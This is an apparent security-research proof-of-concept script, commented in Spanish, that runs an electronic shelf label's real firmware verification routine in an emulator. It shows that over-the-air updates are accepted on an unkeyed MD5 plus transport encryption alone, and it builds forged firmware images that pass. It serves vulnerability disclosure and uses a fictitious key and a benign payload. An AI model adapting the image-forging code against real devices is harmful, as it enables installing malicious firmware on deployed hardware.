#!/usr/bin/env python3
# -*- coding: utf-8 -*-
#
# ota_f01_poc.py  -  PoC de F-01 / V-1 (OTA sin firma) por EMULACION
# ============================================================================
# QUE DEMUESTRA
#   Que la ruta de actualizacion de firmware de la ESL NO verifica autenticidad
#   (ni firma ni MAC): la aceptacion de una imagen depende solo de (a) que el
#   bloque llegue cifrado con la clave AES de transporte y (b) un MD5 correcto
#   (hash SIN clave = integridad, calculable por cualquiera). Con la clave,
#   cualquiera forja una imagen aceptable.
#
#   El PoC ejecuta el CODIGO REAL del firmware (app_ota_image_verify_and_reset,
#   0x4948) sobre las imagenes del dump y observa que acepta una imagen
#   fabricada localmente -> escribe el registro OTA pendiente (magic 0x66886688)
#   y pide reset. Despues tampea el payload para mostrar que el unico guardian
#   es el MD5, no una firma.
#
# POR QUE NO ES UN ARMA
#   - Corre en Unicorn sobre el dump NO APROVISIONADO (claves reales = 0xFF).
#   - Usa una clave AES FICTICIA (abajo). La imagen resultante solo seria
#     aceptada por un dispositivo que tuviera ESA clave ficticia; NO sirve
#     contra unidades de campo (que usan otra clave, real, que este PoC no
#     conoce ni extrae).
#   - No produce una imagen desplegable: el lado AES es ilustrativo y el lado
#     firmware corre emulado, no contra hardware.
#
# USO
#   <venv>/bin/python ota_f01_poc.py
# ============================================================================

import struct, hashlib, sys
from unicorn import *
from unicorn.arm_const import *
from Crypto.Cipher import AES

BASE = ""
flash = bytearray(open(BASE + "flash_original.bin", "rb").read())
rom   = open(BASE + "rom_original.bin", "rb").read()
ram0  = open(BASE + "ram_original.bin", "rb").read()

# ---------------------------------------------------------------------------
# CLAVE AES FICTICIA - solo demostracion. NO es una clave real ni de parque.
# ---------------------------------------------------------------------------
FAKE_KEY = bytes.fromhex("00112233445566778899aabbccddeeff")

# ---- direcciones (del IDB) ----
VERIFY     = 0x4948      # app_ota_image_verify_and_reset()
STAGING    = 0xF000      # area de staging (en el dump es flash interna)
REC_RAM    = 0x20002B70  # off_4A90: registro bim_ota_record_t en RAM (pre-flash)
FLASHWR_FN = 0xCB28      # app_flash_1D000_write_off600_crc_retry3  (escribe 0x1D600)
RESET_FN   = 0xDA18      # sys_system_reset_irq_disabled
ERASE_FN   = 0xD874      # hal_flash_erase_image_region  (ruta de RECHAZO)
NODE_ID_PTR = 0x20002C24 # off_4A78[0]: id del nodo que la imagen debe apuntar
SENTINEL   = 0xFFFFFFF0  # LR centinela

# id del nodo que exige el firmware (4 bytes, del RAM del dump)
NODE_ID = ram0[NODE_ID_PTR - 0x20000000: NODE_ID_PTR - 0x20000000 + 4]

# ---------------------------------------------------------------------------
def crc16_ccitt(data, crc=0):
    for b in data:
        crc ^= b << 8
        for _ in range(8):
            crc = ((crc << 1) ^ 0x1021) & 0xFFFF if (crc & 0x8000) else (crc << 1) & 0xFFFF
    return crc

def build_image(payload, dst, node_id, flag=0x01, typ=0x01, md5_over=None):
    """Construye la imagen de staging exactamente como la lee 0x4948.
       layout @0xF000: MD5[16] | pad2 | flag | type | N | ids[4N] | meta[14] | payload
       MD5 se calcula sobre todo desde 0xF010. 'md5_over' permite forzar un MD5
       sobre otros bytes (para el caso de tampering)."""
    N = 1
    ids = node_id
    meta = struct.pack("<IIIH", dst, 0, len(payload), crc16_ccitt(payload))  # dst,?,len,crc16
    tail = bytes([0x00, 0x00, flag, typ, N])          # 0xF010,0xF011, flag, type, N
    hashed = tail + ids + meta + payload              # region desde 0xF010
    digest = hashlib.md5(md5_over if md5_over is not None else hashed).digest()
    return digest + hashed

# ---------------------------------------------------------------------------
def new_uc():
    uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
    def mmap(a, sz): uc.mem_map(a, (sz + 0xFFF) & ~0xFFF)
    mmap(0, len(flash));            uc.mem_write(0, bytes(flash))
    mmap(0x10000000, len(rom));     uc.mem_write(0x10000000, rom)
    mmap(0x11000000, 0x2000)                     # GPRAM scratch (MD5 usa 0x11000000)
    mmap(0x20000000, len(ram0));    uc.mem_write(0x20000000, ram0)
    return uc

def run_verify(image, label):
    """Planta 'image' en staging, ejecuta 0x4948 y reporta ACEPTADA/RECHAZADA."""
    uc = new_uc()
    uc.mem_write(STAGING, image)
    outcome = {"accepted": False, "rejected": False, "record": None}

    def hook(uc, addr, size, ud):
        if addr == FLASHWR_FN:
            rec = bytes(uc.mem_read(REC_RAM, 19))
            outcome["record"] = rec
            uc.reg_write(UC_ARM_REG_R0, 0); uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR) | 1)
            return
        if addr == RESET_FN:
            outcome["accepted"] = True
            uc.emu_stop(); return
        if addr == ERASE_FN:
            outcome["rejected"] = True
            uc.emu_stop(); return

    uc.hook_add(UC_HOOK_CODE, hook)
    uc.reg_write(UC_ARM_REG_SP, 0x20004C00)
    uc.reg_write(UC_ARM_REG_LR, SENTINEL)
    try:
        uc.emu_start(VERIFY | 1, 0, count=5_000_000)
    except UcError as e:
        if not (outcome["accepted"] or outcome["rejected"]):
            print("  [UcError] %s pc=%#x" % (e, uc.reg_read(UC_ARM_REG_PC)))

    print("  %-34s -> %s" % (label,
          "ACEPTADA (registro OTA pendiente escrito + reset)" if outcome["accepted"]
          else "RECHAZADA (imagen borrada)" if outcome["rejected"]
          else "indeterminado"))
    if outcome["record"]:
        r = outcome["record"]
        crc16, magic, src, dst, ln = struct.unpack("<HIIII", r[:18])
        print("     registro @0x1D600: magic=%#010x src=%#010x dst=%#010x len=%d crc16=%#06x"
              % (magic, src, dst, ln, crc16))
    return outcome

# ---------------------------------------------------------------------------
def main():
    print("=" * 74)
    print("PoC F-01 / V-1  -  OTA sin firma (emulacion, dump NO aprovisionado)")
    print("clave AES FICTICIA:", FAKE_KEY.hex(), " (demo; no es clave real/parque)")
    print("id de nodo exigido por el firmware:", NODE_ID.hex(), "(@%#x)" % NODE_ID_PTR)
    print("=" * 74)

    # payload de ejemplo que un atacante querria instalar (benigno aqui)
    payload = b"POC-FW-IMAGE: carga arbitraria instalada via OTA sin firma.\x00"
    payload += b"\x00" * ((16 - len(payload) % 16) % 16)   # multiplo de 16 para AES-ECB
    DST = 0x00000000   # el BIM copiaria el payload a esta direccion de la app

    # --- lado TRANSPORTE: lo que viajaria por RF, cifrado con la clave ficticia ---
    ct = AES.new(FAKE_KEY, AES.MODE_ECB).encrypt(payload)
    print("\n[1] Transporte: payload cifrado AES-128-ECB con la clave FICTICIA")
    print("    (esto es lo que el dispositivo descifraria con su clave configurada)")
    print("    ciphertext[:32] =", ct[:32].hex())
    print("    -> util SOLO contra un equipo que tenga esta clave ficticia.")

    # --- lado FIRMWARE: la imagen descifrada se estaciona y se verifica ---
    print("\n[2] Firmware (codigo real @0x4948): aceptacion de la imagen forjada")
    img = build_image(payload, DST, NODE_ID)
    run_verify(img, "imagen valida (MD5 correcto)")

    print("\n[3] Prueba de que NO hay firma: tamper del payload dejando el MD5 viejo")
    tampered = bytearray(img)
    tampered[-5] ^= 0xFF                      # altera un byte del payload
    run_verify(bytes(tampered), "payload tampeado, MD5 sin tocar")

    print("\n[4] El MD5 NO es barrera de autenticidad: se recalcula (sin clave) y pasa")
    payload2 = bytearray(payload); payload2[-5] ^= 0xFF
    img2 = build_image(bytes(payload2), DST, NODE_ID)
    run_verify(img2, "payload alterado + MD5 recomputado")

    print("\n" + "=" * 74)
    print("CONCLUSION: la aceptacion depende solo de clave de transporte + MD5.")
    print("No hay firma/autenticidad (F-01/V-1). Quien tenga la clave forja imagenes")
    print("que el dispositivo acepta e instala. Aqui la clave es ficticia y el dump")
    print("no esta aprovisionado -> nada de esto es desplegable contra campo.")
    print("=" * 74)

if __name__ == "__main__":
    main()
